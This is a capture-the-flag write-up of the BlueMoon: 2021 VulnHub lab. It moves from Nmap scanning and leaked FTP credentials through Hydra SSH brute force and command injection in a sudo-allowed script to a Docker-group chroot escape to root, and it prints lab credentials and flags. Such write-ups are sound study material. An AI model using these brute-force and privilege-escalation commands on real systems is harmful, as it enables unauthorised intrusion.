# BlueMoon: 2021 — VulnHub Writeup

> Difficulty: Beginner–Intermediate
> Attacker IP: `192.168.0.145`
> Target IP: `192.168.0.202`

Reference: [BlueMoon: 2021 | ART3M1S](https://art3m1s.gitbook.io/art3m1s/lab-assessment-y/bluemoon-2021)

**Methodology followed:** Reconnaissance → Web Enumeration → Foothold (FTP) → Credential Attack (SSH) → Initial Access → Privilege Escalation → Root.

---

## 1. Reconnaissance

### 1.1 Host Discovery

Before scanning, the local subnet was swept with a passive ARP capture to identify which hosts were live and to pick out the target VM among them. The vendor string `PCS Systemtechnik GmbH` is the Oracle VirtualBox NIC vendor, which is how `192.168.0.202` was identified as the lab target rather than another device on the network.

![ARP scan identifying live hosts, with the VirtualBox NIC at 192.168.0.202](./screenshots/01-arp-scan.png)

*Figure 1: ARP scan output. The VirtualBox vendor tag on `192.168.0.202` confirms it as the target VM.*

### 1.2 Port / Service Scan

With the target confirmed, an aggressive Nmap scan (`-sC -sV -Pn -vv`) was run to enumerate open ports, running services, and their versions. This step decides which attack surface is available before anything else is attempted.

```
nmap -sC -sV -Pn -vv -oN bluemoon_nmap.txt 192.168.0.202
```

![Nmap scan starting against the target](./screenshots/02-nmap-scan-start.png)

*Figure 2: Nmap scan launched against `192.168.0.202`, showing the SYN stealth scan discovering ports 21, 22 and 80.*

![Nmap results showing vsftpd, OpenSSH and the SSH host keys](./screenshots/03-nmap-scan-ports.png)

*Figure 3: Service/version detection confirms `vsftpd 3.0.3` on FTP and `OpenSSH 7.9p1` on SSH, with host key fingerprints.*

![Nmap results showing the Apache HTTP service and page title](./screenshots/04-nmap-scan-details.png)

*Figure 4: Apache httpd 2.4.38 on port 80, with the page title `BlueMoon:2021`, confirming the web service is in scope.*

![Nmap scan completing](./screenshots/05-nmap-scan-complete.png)

*Figure 5: Scan completes — 1 host up, 3 open ports found.*

**Result:** three services in scope — **FTP (21)**, **SSH (22)**, **HTTP (80)**.

---

## 2. Web Enumeration

Browsing to `http://192.168.0.202` returned a generic maintenance page, which gave no useful information on its own, so the next step was to look for hidden content rather than trust the page at face value.

Further directory/content discovery led to `http://192.168.0.202/hidden_text`:

![Maintenance page shown at the web root](./screenshots/06-web-maintenance-page.png)

*Figure 6: The default page at `/hidden_text` as rendered in the browser.*

Inspecting that page revealed a **QR code image** with an accompanying note containing a leaked FTP automation script:

![QR code and note leaking an FTP automation script with credentials](./screenshots/07-leaked-ftp-creds-qr.png)

*Figure 7: The leaked note embeds a bash script that hardcodes FTP credentials — a classic information-disclosure flaw.*

```bash
#!/bin/bash
HOST=ip
USER=userftp
PASSWORD=ftpp@ssword

ftp -inv $HOST user $USER $PASSWORD
bye
EOF
```

**Result:** a valid FTP credential pair was exposed — **`userftp` / `ftpp@ssword`**.

---

## 3. FTP Access — Foothold Data

Using the leaked credentials, the FTP service was logged into to see what files the account could reach, since credentials exposed on a public-facing page are often reused for a real foothold.

```
ftp 192.168.0.202
Name: userftp
Password: ftpp@ssword
230 Login successful.
```

![FTP login successful and directory listing showing information.txt and p_lists.txt](./screenshots/08-ftp-login-listing.png)

*Figure 8: Logged into FTP as `userftp`; the directory listing shows two retrievable files.*

```
ftp> ls -la
-rw-r--r--   1 0   0        147  information.txt
-rw-r--r--   1 0   0        363  p_lists.txt

ftp> mget *
```

![FTP file transfer completing for both files](./screenshots/09-ftp-download-complete.png)

*Figure 9: Both files downloaded successfully — `information.txt` (147 bytes) and `p_lists.txt` (363 bytes).*

**Result:** two files were retrieved —

- **`information.txt`** — contained a username hint (`robin`)
- **`p_lists.txt`** — a custom password wordlist (363 bytes), evidently built for this specific target

---

## 4. SSH Brute Force

With a candidate username and a small, targeted wordlist in hand, the next logical step was a credential attack against SSH rather than a generic brute force, since the wordlist was clearly purpose-built for this box.

```
hydra -l robin -P p_lists.txt ssh://192.168.0.202
```

![Hydra successfully cracking the SSH password for robin](./screenshots/10-hydra-bruteforce.png)

*Figure 10: Hydra finds a valid password for `robin` on the first attempt, confirming the wordlist was tailored to this account.*

**Result:** valid credentials obtained — **`robin` / `k4rv3ndh4nh4ck3r`**

---

## 5. Initial Shell Access

```
ssh robin@192.168.0.202
```

![SSH login as robin succeeding](./screenshots/11-ssh-login.png)

*Figure 11: SSH session established as `robin` on the BlueMoon host.*

### User Flag

Once inside, the user flag was retrieved to confirm the initial foothold before moving on to privilege escalation:

```
robin@BlueMoon:~$ cat user1.txt
You Gained User-1 Flag

  ==> Fl4g{u5er1r34ch3d5ucc355fully}
```

---

## 6. Privilege Escalation — Part 1: `robin` → `jerry`

Checking sudo privileges is a standard next step after gaining a low-privilege shell, since misconfigured sudo rules are one of the most common escalation paths on these boxes.

```
robin@BlueMoon:~$ sudo -l
```

```
User robin may run the following commands on bluemoon:
    (jerry) NOPASSWD: /home/robin/project/feedback.sh
```

Inspecting the script showed it reads free-text input and then executes that input directly as a shell command (`$feedback`), with no sanitization. That is a command-injection flaw: whatever is typed as "feedback" is run as-is.

![User flag retrieved, sudo -l output, and feedback.sh script content](./screenshots/12-user-flag-sudo-feedback-script.png)

*Figure 12: The user flag, the sudo rule allowing `feedback.sh` to run as `jerry`, and the vulnerable script itself.*

```bash
#!/bin/bash
clear
echo -e "Script For FeedBack\n"
read -p "Enter Your Name : " name
echo ""
read -p "Enter You FeedBack About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null
echo -e "\nThanks For Your FeedBack ... !\n"
```

Exploiting this, the script was run as `jerry` and `/bin/bash` was supplied as the "feedback" value to spawn a shell as that user:

```
sudo -u jerry /home/robin/project/feedback.sh
```

- Name: `x`
- Feedback: `/bin/bash`

![Shell escalated to jerry, who is in the docker group](./screenshots/13-feedback-script-exploit-jerry.png)

*Figure 13: `whoami` and `id` confirm the shell is now running as `jerry`, a member of the `docker` group.*

```
whoami
jerry
id
uid=1002(jerry) gid=1002(jerry) groups=1002(jerry),114(docker)
```

**Result:** shell escalated to **`jerry`**, who is a member of the **`docker`** group — the next privilege-escalation vector.

---

## 7. Privilege Escalation — Part 2: `jerry` → `root` (Docker Group Abuse)

Being in the `docker` group without being `root` is a well-known privilege-escalation vector, because the Docker daemon itself runs as root: any container that user can launch can mount the host filesystem and be used to read or write it as root.

```
docker images
```

![Docker images available to jerry](./screenshots/14-docker-images.png)

*Figure 14: An `alpine` image is already available, which is enough to mount the host filesystem.*

```
REPOSITORY  TAG     IMAGE ID       CREATED      SIZE
alpine      latest  28f6e2705743   5 years ago  5.61MB
```

The host's root filesystem was mounted into a new container and the container was `chroot`'d into it, which effectively hands over a root shell on the real host, not just inside the container:

```
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

![whoami and id confirming root after the Docker escape](./screenshots/15-docker-root-escape.png)

*Figure 15: After the chroot, `whoami` returns `root` and `id` shows `uid=0(root)` — full root access on the host.*

```
whoami
root
id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4(adm),6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
```

**Result:** full root access on the host achieved.

### Root Flag

```
# cat /root/root.txt
```

![Root flag captured](./screenshots/16-root-flag.png)

*Figure 16: Root flag retrieved, confirming root was successfully obtained — `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`.*

```
==> Congratulations <==
You Reached Root ... !

Root-Flag
    Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}

Created By
    Kirthik - Karvendhan
Instagram = ___kirthik___
!......Bye See You Again......!
```

---

## 8. Summary

| Stage     | Technique                                           | Result                                   |
| --------- | ---------------------------------------------------- | ----------------------------------------- |
| Recon     | ARP scan + Nmap                                     | Found FTP, SSH, HTTP                     |
| Web       | Hidden endpoint (`/hidden_text`)                    | Leaked FTP credentials via QR/note        |
| FTP       | Login with leaked creds                             | Downloaded username hint + password list  |
| SSH       | Hydra brute-force with custom wordlist              | Valid creds for `robin`                   |
| PrivEsc 1 | Sudo misconfig + command injection in `feedback.sh` | Shell as `jerry`                          |
| PrivEsc 2 | Docker group abuse (host filesystem mount)          | Full `root` access                        |

### Key Takeaways

- **Information disclosure** (hidden web paths, leaked scripts) is often the easiest initial foothold.
- **Weak/reused credentials** combined with a leaked, purpose-built wordlist make brute-forcing trivial.
- **Unsanitized user input executed as a shell command** (`$feedback`) is a critical vulnerability — never `eval`/execute raw input.
- **Docker group membership is effectively root-equivalent** and should be treated with the same caution as sudo access.

---

## Tools Used

- `arp-scan` / packet capture
- `nmap`
- Web browser / manual enumeration
- `ftp`
- `hydra`
- `ssh`
- `docker`

---

*Writeup based on a personal lab run against the BlueMoon: 2021 VulnHub machine, for educational / learning purposes.*
